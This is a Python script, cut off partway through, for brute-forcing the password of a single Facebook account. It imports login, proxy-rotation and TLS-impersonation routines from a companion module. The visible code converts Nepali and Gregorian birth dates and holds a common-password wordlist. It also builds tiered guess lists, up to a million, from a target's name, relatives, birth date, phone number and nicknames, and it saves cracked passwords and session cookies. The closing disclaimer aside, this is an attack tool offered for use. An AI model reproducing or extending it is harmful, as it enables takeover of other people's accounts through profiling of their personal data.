#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
fb_brute_single.py  -  SINGLE-UID edition of fb_brute_pc.py

Same engine, same crypto, same request fields, same output files as
fb_brute_pc.py (imported directly from it) - but built to crack ONE Facebook
account with a smart, personalised password list instead of many accounts.

  * login logic      : fb_brute_pc.establish_session / attempt_login / classify
                       (#PWD_BROWSER:5 envelope, comet XHR or device form,
                       curl_cffi TLS impersonation, rotating proxies,
                       per-worker session recycling, key refresh)
  * target info      : UID (used ONLY as the login identifier, never inside a
                       password), first name, last name, family / relative names
                       (any number), DOB in AD and BS (auto-converted between
                       Bikram Sambat and Gregorian), phone number, extra words
                       (nickname, crush, village, college, ...)
  * combination tiers: BASIC  (first 5,000 highest-probability candidates)
                       SMART  (first 50,000 - adds dates, prefixes, leet, ...)
                       HACKER (every plausible structured candidate < 15 chars)
  * workers          : N workers all pull different candidates for the SAME
                       UID at the same time (each with its own session / proxy)
  * outputs          : Desktop/cookie.txt      uid|password|cookie   (login OK)
                       Desktop/checkpoint.txt  uid|password          (2FA / CP)
                       Desktop/fb_single_progress.json  (resume support)

SETUP:
    pip install requests pynacl cryptography   (or pycryptodome)
    pip install curl_cffi                      (optional, better TLS fingerprint)

RUN:
    python fb_brute_single.py
    python fb_brute_single.py --check          (test that FB login is reachable)

Use this only on accounts you own or are allowed to test.
"""

import collections
import datetime
import json
import os
import random
import re
import sys
import threading
import time
import unicodedata

try:
    import fb_brute_pc as fb
except ImportError:                                  # run from another folder
    sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
    import fb_brute_pc as fb


# =========================================================================== #
# 1. Nepali calendar (Bikram Sambat) <-> Gregorian (AD)                       #
# =========================================================================== #
# Month lengths for BS years 1992..2100 (Baisakh .. Chaitra).
# Reference point: BS 1992-01-01 == AD 1935-04-13.
BS_MONTH_DAYS = {
    1992: [31, 32, 31, 32, 31, 30, 30, 30, 29, 30, 29, 31],
    1993: [31, 31, 31, 32, 31, 31, 30, 29, 30, 29, 30, 30],
    1994: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    1995: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 30],
    1996: [31, 32, 31, 32, 31, 30, 30, 30, 29, 30, 29, 31],
    1997: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    1998: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    1999: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 31],
    2000: [30, 32, 31, 32, 31, 30, 30, 30, 29, 30, 29, 31],
    2001: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2002: [31, 31, 32, 32, 31, 30, 30, 29, 30, 29, 30, 30],
    2003: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 31],
    2004: [30, 32, 31, 32, 31, 30, 30, 30, 29, 30, 29, 31],
    2005: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2006: [31, 31, 32, 32, 31, 30, 30, 29, 30, 29, 30, 30],
    2007: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 31],
    2008: [31, 31, 31, 32, 31, 31, 29, 30, 30, 29, 29, 31],
    2009: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2010: [31, 31, 32, 32, 31, 30, 30, 29, 30, 29, 30, 30],
    2011: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 31],
    2012: [31, 31, 31, 32, 31, 31, 29, 30, 30, 29, 30, 30],
    2013: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2014: [31, 31, 32, 32, 31, 30, 30, 29, 30, 29, 30, 30],
    2015: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 31],
    2016: [31, 31, 31, 32, 31, 31, 29, 30, 30, 29, 30, 30],
    2017: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2018: [31, 32, 31, 32, 31, 30, 30, 29, 30, 29, 30, 30],
    2019: [31, 32, 31, 32, 31, 30, 30, 30, 29, 30, 29, 31],
    2020: [31, 31, 31, 32, 31, 31, 30, 29, 30, 29, 30, 30],
    2021: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2022: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 30],
    2023: [31, 32, 31, 32, 31, 30, 30, 30, 29, 30, 29, 31],
    2024: [31, 31, 31, 32, 31, 31, 30, 29, 30, 29, 30, 30],
    2025: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2026: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 31],
    2027: [30, 32, 31, 32, 31, 30, 30, 30, 29, 30, 29, 31],
    2028: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2029: [31, 31, 32, 31, 32, 30, 30, 29, 30, 29, 30, 30],
    2030: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 31],
    2031: [30, 32, 31, 32, 31, 30, 30, 30, 29, 30, 29, 31],
    2032: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2033: [31, 31, 32, 32, 31, 30, 30, 29, 30, 29, 30, 30],
    2034: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 31],
    2035: [30, 32, 31, 32, 31, 31, 29, 30, 30, 29, 29, 31],
    2036: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2037: [31, 31, 32, 32, 31, 30, 30, 29, 30, 29, 30, 30],
    2038: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 31],
    2039: [31, 31, 31, 32, 31, 31, 29, 30, 30, 29, 30, 30],
    2040: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2041: [31, 31, 32, 32, 31, 30, 30, 29, 30, 29, 30, 30],
    2042: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 31],
    2043: [31, 31, 31, 32, 31, 31, 29, 30, 30, 29, 30, 30],
    2044: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2045: [31, 32, 31, 32, 31, 30, 30, 29, 30, 29, 30, 30],
    2046: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 31],
    2047: [31, 31, 31, 32, 31, 31, 30, 29, 30, 29, 30, 30],
    2048: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2049: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 30],
    2050: [31, 32, 31, 32, 31, 30, 30, 30, 29, 30, 29, 31],
    2051: [31, 31, 31, 32, 31, 31, 30, 29, 30, 29, 30, 30],
    2052: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2053: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 30],
    2054: [31, 32, 31, 32, 31, 30, 30, 30, 29, 30, 29, 31],
    2055: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2056: [31, 31, 32, 31, 32, 30, 30, 29, 30, 29, 30, 30],
    2057: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 31],
    2058: [30, 32, 31, 32, 31, 30, 30, 30, 29, 30, 29, 31],
    2059: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2060: [31, 31, 32, 32, 31, 30, 30, 29, 30, 29, 30, 30],
    2061: [31, 32, 31, 32, 31, 30, 30, 30, 29, 30, 29, 31],
    2062: [30, 32, 31, 32, 31, 31, 29, 30, 29, 30, 29, 31],
    2063: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2064: [31, 31, 32, 32, 31, 30, 30, 29, 30, 29, 30, 30],
    2065: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 31],
    2066: [31, 31, 31, 32, 31, 31, 29, 30, 30, 29, 29, 31],
    2067: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2068: [31, 31, 32, 32, 31, 30, 30, 29, 30, 29, 30, 30],
    2069: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 31],
    2070: [31, 31, 31, 32, 31, 31, 29, 30, 30, 29, 30, 30],
    2071: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2072: [31, 32, 31, 32, 31, 30, 30, 29, 30, 29, 30, 30],
    2073: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 31],
    2074: [31, 31, 31, 32, 31, 31, 30, 29, 30, 29, 30, 30],
    2075: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2076: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 30],
    2077: [31, 32, 31, 32, 31, 30, 30, 30, 29, 30, 29, 31],
    2078: [31, 31, 31, 32, 31, 31, 30, 29, 30, 29, 30, 30],
    2079: [31, 31, 32, 31, 31, 31, 30, 29, 30, 29, 30, 30],
    2080: [31, 32, 31, 32, 31, 30, 30, 30, 29, 29, 30, 30],
    2081: [31, 32, 31, 32, 31, 30, 30, 30, 29, 30, 29, 31],
    2082: [31, 31, 32, 31, 31, 30, 30, 30, 29, 30, 30, 30],
    2083: [31, 31, 32, 31, 31, 30, 30, 30, 29, 30, 30, 30],
    2084: [31, 31, 32, 31, 31, 30, 30, 30, 29, 30, 30, 30],
    2085: [31, 32, 31, 32, 30, 31, 30, 30, 29, 30, 30, 30],
    2086: [30, 32, 31, 32, 31, 30, 30, 30, 29, 30, 30, 30],
    2087: [31, 31, 32, 31, 31, 31, 30, 30, 30, 30, 30, 30],
    2088: [30, 31, 32, 32, 30, 31, 30, 30, 29, 30, 30, 30],
    2089: [30, 32, 31, 32, 31, 30, 30, 30, 29, 30, 30, 30],
    2090: [30, 32, 31, 32, 31, 30, 30, 30, 29, 30, 30, 30],
    2091: [31, 31, 32, 31, 31, 31, 30, 30, 29, 30, 30, 30],
    2092: [30, 31, 32, 32, 31, 30, 30, 30, 29, 30, 30, 30],
    2093: [30, 32, 31, 32, 31, 30, 30, 30, 29, 30, 30, 30],
    2094: [31, 31, 32, 31, 31, 30, 30, 30, 29, 30, 30, 30],
    2095: [31, 31, 32, 31, 31, 31, 30, 29, 30, 30, 30, 30],
    2096: [30, 31, 32, 32, 31, 30, 30, 29, 30, 29, 30, 30],
    2097: [31, 32, 31, 32, 31, 30, 30, 30, 29, 30, 30, 30],
    2098: [31, 31, 32, 31, 31, 31, 29, 30, 29, 30, 29, 31],
    2099: [31, 31, 32, 31, 31, 31, 30, 29, 29, 30, 30, 30],
    2100: [31, 32, 31, 32, 30, 31, 30, 29, 30, 29, 30, 30],
}
BS_EPOCH_AD = datetime.date(1935, 4, 13)      # BS 1992-01-01


def bs_to_ad(y, m, d):
    """(BS y, m, d) -> datetime.date or None when invalid / out of range."""
    if y not in BS_MONTH_DAYS or not (1 <= m <= 12):
        return None
    if not (1 <= d <= BS_MONTH_DAYS[y][m - 1]):
        return None
    days = 0
    for yy in range(1992, y):
        days += sum(BS_MONTH_DAYS[yy])
    days += sum(BS_MONTH_DAYS[y][:m - 1]) + (d - 1)
    return BS_EPOCH_AD + datetime.timedelta(days=days)


def ad_to_bs(date):
    """datetime.date -> (BS y, m, d) or None when out of the table's range."""
    days = (date - BS_EPOCH_AD).days
    if days < 0:
        return None
    y = 1992
    while y in BS_MONTH_DAYS:
        yd = sum(BS_MONTH_DAYS[y])
        if days < yd:
            break
        days -= yd
        y += 1
    if y not in BS_MONTH_DAYS:
        return None
    m = 1
    for ml in BS_MONTH_DAYS[y]:
        if days < ml:
            break
        days -= ml
        m += 1
    return y, m, days + 1


MONTH_NAMES = {
    "jan": 1, "january": 1, "feb": 2, "february": 2, "mar": 3, "march": 3,
    "apr": 4, "april": 4, "may": 5, "jun": 6, "june": 6, "jul": 7, "july": 7,
    "aug": 8, "august": 8, "sep": 9, "sept": 9, "september": 9, "oct": 10,
    "october": 10, "nov": 11, "november": 11, "dec": 12, "december": 12,
}


def _ymd_ok(ys, ms, ds, min_year, max_year, month_days):
    try:
        y, m, d = int(ys), int(ms), int(ds)
    except (TypeError, ValueError):
        return None
    if len(str(ys)) <= 2 and y < 100:
        y += 2000
    if not (min_year <= y <= max_year) or not (1 <= m <= 12):
        return None
    if month_days is not None:
        if y not in month_days or not (1 <= d <= month_days[y][m - 1]):
            return None
    else:
        try:
            datetime.date(y, m, d)
        except ValueError:
            return None
    return y, m, d


def _parse_date(raw, min_year, max_year, month_days=None):
    """Forgiving date parser: Y-M-D, D/M/Y, M/D/Y, DDMMYYYY, '15 may 2003' ..."""
    s = (raw or "").strip().lower()
    if not s:
        return None
    s = s.replace(",", " ")
    for name in sorted(MONTH_NAMES, key=len, reverse=True):
        if re.search(r"\b%s\b" % re.escape(name), s):
            s = re.sub(r"\b%s\b" % re.escape(name), " %d " % MONTH_NAMES[name], s)
            nums = re.findall(r"\d+", s)
            if len(nums) == 3:
                a, b, c = nums
                for yy, mm, dd in ((c, b, a), (c, a, b), (a, b, c)):
                    res = _ymd_ok(yy, mm, dd, min_year, max_year, month_days)
                    if res:
                        return res
            return None
    parts = re.findall(r"\d+", s)
    if len(parts) == 1 and len(parts[0]) == 8:
        p = parts[0]
        for yy, mm, dd in ((p[:4], p[4:6], p[6:]), (p[4:], p[2:4], p[:2])):
            res = _ymd_ok(yy, mm, dd, min_year, max_year, month_days)
            if res:
                return res
        return None
    if len(parts) != 3:
        return None
    a, b, c = parts
    if len(a) == 4:
        orders = ((a, b, c), (c, b, a), (c, a, b))
    elif len(c) == 4:
        orders = ((c, b, a), (c, a, b), (a, b, c))
    else:                                   # two-digit year: assume it comes last
        orders = ((c, b, a), (c, a, b))
    for yy, mm, dd in orders:
        res = _ymd_ok(yy, mm, dd, min_year, max_year, month_days)
        if res:
            return res
    return None


def parse_ad_date(raw, today=None):
    today = today or datetime.date.today()
    return _parse_date(raw, 1900, today.year, None)


def parse_bs_date(raw):
    return _parse_date(raw, min(BS_MONTH_DAYS), max(BS_MONTH_DAYS), BS_MONTH_DAYS)


# =========================================================================== #
# 2. Password candidate generator                                             #
# =========================================================================== #

MIN_PASSWORD_LEN = 6
MAX_PASSWORD_LEN = 14                # strictly "under 15 characters"
HACKER_CAP = 1_000_000               # safety cap for huge profiles
BASIC_SIZE = 5000
SMART_SIZE = 50000

TOP_NUMS = [
    "1", "12", "123", "1234", "12345", "123456", "1234567", "12345678",
    "123456789", "1234567890", "007", "786", "143", "111", "000", "321",
    "420", "555", "777", "888", "999", "11", "22", "01", "07", "10", "13",
    "21", "24", "69", "99", "100", "101", "1000", "2020", "2021", "2022",
    "2023", "2024", "2025", "2026", "2000",
]

TOP_SYMS = [
    "!", "@", "#", ".", "_", "$", "@123", "!123", "#123", "@1", "!1", "@321",
    "1!", "123!", "123@", "123#", "@1234", "1234!", "@007", "_123", ".123",
    "@786", "!!", "1@", "@2024", "@2025", "@2026", "#1", "@99", "@143",
    "!@#", "@#", "_1", "@12", "12@", "@12345",
]

AFFIX_WORDS = [
    "love", "luv", "king", "queen", "prince", "princess", "angel", "baby",
    "babu", "sanu", "maya", "mero", "don", "boss", "hero", "cool", "star",
    "gamer", "official", "khan", "rock", "god", "jesus", "krishna", "ram",
    "shiva", "aama", "baba", "didi", "bhai", "bahini", "dai", "kanxa",
    "timro", "hamro", "pagal", "priya",
]

NAME_PREFIXES = ["mr", "iam", "im", "its", "hey", "real", "super", "the",
                 "official", "my"]

NEPAL_COMMON = [
    "nepal123", "nepal12", "nepal@123", "nepal1", "nepal", "kathmandu",
    "kathmandu123", "nepali", "nepali123", "ilovenepal", "977123",
    "nepal@1234", "Nepal123", "NEPAL123", "kathmandu@123", "hamrobazar",
    "meronepal", "aamasantar", "gorkhali", "gurkha", "momo123", "kathmandu1",
    "nepal1234", "nepal@1", "nepal@12", "nepal@2024", "nepal@2025",
    "kathmandu@1", "kathmandu1", "mynepal", "iloveyou", "merodesh", "meronepal1",
]

# Global top-1000 passwords (SecLists / xato-net-10-million, MIT licence).
COMMON_PASSWORDS = [w for w in """
123456
password
12345678
qwerty
123456789
12345
1234
111111
1234567
dragon
123123
baseball
abc123
football
monkey
letmein
696969
shadow
master
666666
qwertyuiop
123321
mustang
1234567890
michael
654321
pussy
superman
1qaz2wsx
7777777
fuckyou
121212
000000
qazwsx
123qwe
killer
trustno1
jordan
jennifer
zxcvbnm
asdfgh
hunter
buster
soccer
harley
batman
andrew
tigger
sunshine
iloveyou
fuckme
2000
charlie
robert
thomas
hockey
ranger
daniel
starwars
klaster
112233
george
asshole
computer
michelle
jessica
pepper
1111
zxcvbn
555555
11111111
131313
freedom
777777
pass
fuck
maggie
159753
aaaaaa
ginger
princess
joshua
cheese
amanda
summer
love
ashley
6969
nicole
chelsea
biteme
matthew
access
yankees
987654321
dallas
austin
thunder
taylor
matrix
william
corvette
hello
martin
heather
secret
fucker
merlin
diamond
1234qwer
gfhjkm
hammer
silver
222222
88888888
anthony
justin
test
bailey
q1w2e3r4t5
patrick
internet
scooter
orange
11111
golfer
cookie
richard
samantha
bigdog
guitar
jackson
whatever
mickey
chicken
sparky
snoopy
maverick
phoenix
camaro
sexy
peanut
morgan
welcome
falcon
cowboy
ferrari
samsung
andrea
smokey
steelers
joseph
mercedes
dakota
arsenal
eagles
melissa
boomer
booboo
spider
nascar
monster
tigers
yellow
xxxxxx
123123123
gateway
marina
diablo
bulldog
qwer1234
compaq
purple
hardcore
banana
junior
hannah
123654
porsche
lakers
iceman
money
cowboys
987654
london
tennis
999999
ncc1701
coffee
scooby
0000
miller
boston
q1w2e3r4
fuckoff
brandon
yamaha
chester
mother
forever
johnny
edward
333333
oliver
redsox
player
nikita
knight
fender
barney
midnight
please
brandy
chicago
badboy
iwantu
slayer
rangers
charles
angel
flower
bigdaddy
rabbit
wizard
bigdick
jasper
enter
rachel
chris
steven
winner
adidas
victoria
natasha
1q2w3e4r
jasmine
winter
prince
panties
marine
ghbdtn
fishing
cocacola
casper
james
232323
raiders
888888
marlboro
gandalf
asdfasdf
crystal
87654321
12344321
sexsex
golden
blowme
bigtits
8675309
panther
lauren
angela
bitch
spanky
thx1138
angels
madison
winston
shannon
mike
toyota
blowjob
jordan23
canada
sophie
Password
apples
dick
tiger
razz
123abc
pokemon
qazxsw
55555
qwaszx
muffin
johnson
murphy
cooper
jonathan
liverpoo
david
danielle
159357
jackie
1990
123456a
789456
turtle
horny
abcd1234
scorpion
qazwsxedc
101010
butter
carlos
password1
dennis
slipknot
qwerty123
booger
asdf
1991
black
startrek
12341234
cameron
newyork
rainbow
nathan
john
1992
rocket
viking
redskins
butthead
asdfghjkl
1212
sierra
peaches
gemini
doctor
wilson
sandra
helpme
qwertyui
victor
florida
dolphin
pookie
captain
tucker
blue
liverpool
theman
bandit
dolphins
maddog
packers
jaguar
lovers
nicholas
united
tiffany
maxwell
zzzzzz
nirvana
jeremy
suckit
stupid
porn
monica
elephant
giants
jackass
hotdog
rosebud
success
debbie
mountain
444444
xxxxxxxx
warrior
1q2w3e4r5t
q1w2e3
123456q
albert
metallic
lucky
azerty
7777
shithead
alex
bond007
alexis
1111111
samson
5150
willie
scorpio
bonnie
gators
benjamin
voodoo
driver
dexter
2112
jason
calvin
freddy
212121
creative
12345a
sydney
rush2112
1989
asdfghjk
red123
bubba
4815162342
passw0rd
trouble
gunner
happy
fucking
gordon
legend
jessie
stella
qwert
eminem
arthur
apple
nissan
bullshit
bear
america
1qazxsw2
nothing
parker
4444
rebecca
qweqwe
garfield
01012011
beavis
69696969
jack
asdasd
december
2222
102030
252525
11223344
magic
apollo
skippy
315475
girls
kitten
golf
copper
braves
shelby
godzilla
beaver
fred
tomcat
august
buddy
airborne
1993
1988
lifehack
qqqqqq
brooklyn
animal
platinum
phantom
online
xavier
darkness
blink182
power
fish
green
789456123
voyager
police
travis
12qwaszx
heaven
snowball
lover
abcdef
00000
pakistan
007007
walter
playboy
blazer
cricket
sniper
hooters
donkey
willow
loveme
saturn
therock
redwings
bigboy
pumpkin
trinity
williams
tits
nintendo
digital
destiny
topgun
runner
marvin
guinness
chance
bubbles
testing
fire
november
minecraft
asdf1234
lasvegas
sergey
broncos
cartman
private
celtic
birdie
little
cassie
babygirl
donald
beatles
1313
dickhead
family
12121212
school
louise
gabriel
eclipse
fluffy
147258369
lol123
explorer
beer
nelson
flyers
spencer
scott
lovely
gibson
doggie
cherry
andrey
snickers
buffalo
pantera
metallica
member
carter
qwertyu
peter
alexande
steve
bronco
paradise
goober
5555
samuel
montana
mexico
dreams
michigan
cock
carolina
yankee
friends
magnum
surfer
poopoo
maximus
genius
cool
vampire
lacrosse
asd123
aaaa
christin
kimberly
speedy
sharon
carmen
111222
kristina
sammy
racing
ou812
sabrina
horses
0987654321
qwerty1
pimpin
baby
stalker
enigma
147147
star
poohbear
boobies
147258
simple
bollocks
12345q
marcus
brian
1987
qweasdzxc
drowssap
hahaha
caroline
barbara
dave
viper
drummer
action
einstein
bitches
genesis
hello1
scotty
friend
forest
010203
hotrod
google
vanessa
spitfire
badger
maryjane
friday
alaska
1232323q
tester
jester
jake
champion
billy
147852
rock
hawaii
badass
chevy
420420
walker
stephen
eagle1
bill
1986
october
gregory
svetlana
pamela
1984
music
shorty
westside
stanley
diesel
courtney
242424
kevin
porno
hitman
boobs
mark
12345qwert
reddog
frank
qwe123
popcorn
patricia
aaaaaaaa
1969
teresa
mozart
buddha
anderson
paul
melanie
abcdefg
security
lucky1
lizard
denise
3333
a12345
123789
ruslan
stargate
simpsons
scarface
eagle
123456789a
thumper
olivia
naruto
1234554321
general
cherokee
a123456
vincent
spooky
qweasd
cumshot
Usuckballz1
free
frankie
douglas
death
1980
loveyou
kitty
kelly
veronica
suzuki
semperfi
penguin
mercury
liberty
spirit
scotland
natalie
marley
vikings
system
sucker
king
allison
marshall
1979
098765
qwerty12
hummer
adrian
1985
vfhbyf
sandman
rocky
leslie
antonio
98765432
4321
softball
passion
mnbvcxz
bastard
passport
horney
rascal
howard
franklin
bigred
assman
alexander
homer
redrum
jupiter
claudia
55555555
141414
zaq12wsx
shit
patches
nigger
cunt
raider
infinity
andre
54321
galore
college
russia
kawasaki
bishop
77777777
vladimir
money1
freeuser
wildcats
francis
disney
budlight
brittany
1994
00000000
sweet
oksana
honda
domino
bulldogs
brutus
swordfis
norman
monday
jimmy
ironman
ford
fantasy
9999
7654321
hentai
duncan
cougar
PASSWORD
1977
jeffrey
house
dancer
brooke
timothy
super
marines
justice
digger
connor
patriots
karina
202020
molly
everton
tinker
alicia
rasdzv3
poop
pearljam
stinky
naughty
colorado
123123a
water
test123
ncc1701d
motorola
ireland
asdfg
slut
matt
houston
boogie
zombie
accord
vision
reggie
bradley
kermit
froggy
ducati
avalon
6666
9379992
sarah
saints
logitech
chopper
852456
simpson
madonna
juventus
claire
159951
zachary
yfnfif
wolverin
warcraft
hello123
extreme
penis
peekaboo
fireman
eugene
brenda
123654789
russell
panthers
georgia
smith
skyline
jesus
elizabet
spiderma
smooth
pirate
empire
bullet
8888
virginia
valentin
psycho
predator
arizona
134679
mitchell
alyssa
vegeta
titanic
christ
goblue
fylhtq
wolf
mmmmmm
kirill
indian
hiphop
baxter
awesome
people
danger
roland
mookie
741852963
1111111111
dreamer
bambam
arnold
1981
skipper
serega
rolltide
elvis
changeme
simon
1q2w3e
lovelove
fktrcfylh
denver
tommy
mine
loverboy
hobbes
happy1
alison
nemesis
chevelle
cardinal
burton
wanker
picard
151515
tweety
michael1
147852369
12312
xxxx
windows
turkey
456789
1974
vfrcbv
sublime
1975
galina
bobby
newport
manutd
daddy
american
alexandr
1966
victory
rooster
qqq111
madmax
electric
bigcock
a1b2c3
wolfpack
spring
phpbb
lalala
suckme
spiderman
eric
darkside
classic
raptor
123456789q
hendrix
1982
wombat
avatar
alpha
zxc123
crazy
hard
england
brazil
1978
01011980
wildcat
polina
""".splitlines() if MIN_PASSWORD_LEN <= len(w.strip()) <= MAX_PASSWORD_LEN]
COMMON_PASSWORDS = [w.strip() for w in COMMON_PASSWORDS]


def ascii_tokens(raw):
    """'Ram Bahadur' -> ['ram', 'bahadur'] (letters only, ascii, lowercase)."""
    s = unicodedata.normalize("NFKD", raw or "")
    s = s.encode("ascii", "ignore").decode("ascii").lower()
    return [t for t in re.findall(r"[a-z]+", s) if len(t) >= 2]


def _date_tokens_for(y, m, d):
    """Compact AD/BS date tokens for one calendar date (no separators)."""
    yy = y % 100
    return [
        "%02d%02d%04d" % (d, m, y),          # ddmmyyyy
        "%02d%02d%02d" % (d, m, yy),         # ddmmyy
        "%04d%02d%02d" % (y, m, d),          # yyyymmdd
        "%02d%02d%02d" % (yy, m, d),         # yymmdd
        "%02d%02d%04d" % (m, d, y),          # mmddyyyy
        "%02d%02d%02d" % (m, d, yy),         # mmddyy
        "%02d%02d" % (d, m),                 # ddmm
        "%02d%02d" % (m, d),                 # mmdd
    ]


def _sep_date_tokens(y, m, d):
    """Date tokens written with separators ( - . / _ )."""
    yy = y % 100
    return [
        "%02d-%02d-%04d" % (d, m, y), "%02d.%02d.%04d" % (d, m, y),
        "%02d_%02d_%04d" % (d, m, y),
        "%02d-%02d-%02d" % (d, m, yy), "%02d.%02d.%02d" % (d, m, yy),
        "%04d-%02d-%02d" % (y, m, d), "%04d.%02d.%02d" % (y, m, d),
        "%04d_%02d_%02d" % (y, m, d), "%02d-%02d-%02d" % (yy, m, d),
        "%02d/%02d/%04d" % (d, m, y), "%02d/%02d/%02d" % (d, m, yy),
        "%04d/%02d/%02d" % (y, m, d),
        "%02d-%02d-%04d" % (m, d, y), "%02d.%02d.%04d" % (m, d, y),
    ]


def phone_tokens(raw):
    """Return (tokens, intl_tokens) built from a phone number."""
    d = re.sub(r"\D", "", raw or "")
    if not d:
        return [], []
    if d.startswith("977") and len(d) > 10:
        d = d[3:]
    if d.startswith("0") and len(d) == 11:
        d = d[1:]
    toks = []
    if len(d) >= 10:
        toks.append(d[:10])                  # full local number
    for k in (4, 6, 5, 7, 8, 9, 3):
        if len(d) >= k:
            t = d[-k:]
            if t not in toks and len(set(t)) > 1:     # skip 0000 / 1111 style
                toks.append(t)
    if len(d) >= 10:                          # leading digits too (e.g. 9801...)
        for k in (4, 6):
            t = d[:k]
            if t not in toks:
                toks.append(t)
    intl = []
    full = d[:10] if len(d) >= 10 else d
    if len(full) >= 7:
        intl = ["977" + full, "+977" + full]
    return toks, intl


_LEET_SIMPLE = str.maketrans({"a": "4", "e": "3", "i": "1", "o": "0",
                              "s": "5", "t": "7", "g": "9", "b": "8"})
_LEET_AT = str.maketrans({"a": "@", "e": "3", "i": "1", "o": "0",
                          "s": "5", "t": "7", "g": "9"})


def leet_forms(word):
    out = []
    for table in (_LEET_SIMPLE, _LEET_AT):
        lw = word.translate(table)
        if lw != word and lw not in out:
            out.append(lw)
    return out


def prepare_profile(first, last, family, dob_ad, dob_bs, phone, extras,
                    today=None):
    """Turn the raw user answers into normalised words / number tokens.

    NOTE: the UID is deliberately NOT an input here, so it can never leak into
    a password candidate.
    """
    today = today or datetime.date.today()
    first_parts = ascii_tokens(first)
    last_parts = ascii_tokens(last)
    first_w = "".join(first_parts)
    last_w = "".join(last_parts)

    words = []

    def add_word(w):
        if w and len(w) >= 2 and w not in words:
            words.append(w)

    # --- own name (highest priority) ---
    add_word(first_w)
    add_word(last_w)
    if first_w and last_w:
        add_word(first_w + last_w)
        add_word(last_w + first_w)
    for t in first_parts[1:]:                # middle names
        add_word(t)

    # --- family / relatives ---
    fam_entries = []
    for raw in family:
        toks = ascii_tokens(raw)
        if not toks:
            continue
        fam_entries.append(toks)
        for t in toks:
            add_word(t)
        add_word("".join(toks))

    # --- extra words (nickname, crush, village, college, ...) ---
    extra_entries = []
    for raw in extras:
        toks = ascii_tokens(raw)
        if not toks:
            continue
        extra_entries.append(toks)
        add_word("".join(toks))
        for t in toks:
            add_word(t)

    # --- own first name joined with family / extra names (less likely) ---
    joins = []
    if first_w:
        for toks in fam_entries + extra_entries:
            for t in (toks[0], "".join(toks)):
                if t == first_w:
                    continue
                joins.append(first_w + t)
                joins.append(t + first_w)
    # --- two different relatives' names together (e.g. father + mother) ---
    fam_firsts = []
    for toks in fam_entries:
        if toks[0] not in fam_firsts:
            fam_firsts.append(toks[0])
    for i in range(len(fam_firsts)):
        for j in range(i + 1, len(fam_firsts)):
            joins.append(fam_firsts[i] + fam_firsts[j])
            joins.append(fam_firsts[j] + fam_firsts[i])
    for w in joins:
        add_word(w)

    # --- DOB tokens (AD first, then BS) ---
    ad = tuple(dob_ad) if dob_ad else None
    bs = tuple(dob_bs) if dob_bs else None
    dob_tokens = []

    def add_tok(t):
        t = str(t)
        if t and t not in dob_tokens:
            dob_tokens.append(t)

    if ad:
        add_tok(ad[0])
    if bs:
        add_tok(bs[0])
    if ad:
        for t in _date_tokens_for(*ad):
            add_tok(t)
    if bs:
        for t in _date_tokens_for(*bs):
            add_tok(t)
    if ad:
        add_tok(ad[0] % 100)
    if bs:
        add_tok(bs[0] % 100)

    dob_sep_tokens = []
    for cal in (ad, bs):
        if cal:
            for t in _sep_date_tokens(*cal):
                if t not in dob_sep_tokens and t not in dob_tokens:
                    dob_sep_tokens.append(t)

    # --- age guesses ---
    age_tokens = []
    if ad:
        age = today.year - ad[0]
        for a in (age, age - 1, age + 1):
            if 4 <= a <= 120 and str(a) not in age_tokens:
                age_tokens.append(str(a))

    # --- phone tokens ---
    ptoks, pintl = phone_tokens(phone)

    return {
        "first": first_w, "last": last_w, "first_parts": first_parts,
        "last_parts": last_parts, "words": words, "family": fam_entries,
        "extras": extra_entries, "dob_ad": ad, "dob_bs": bs,
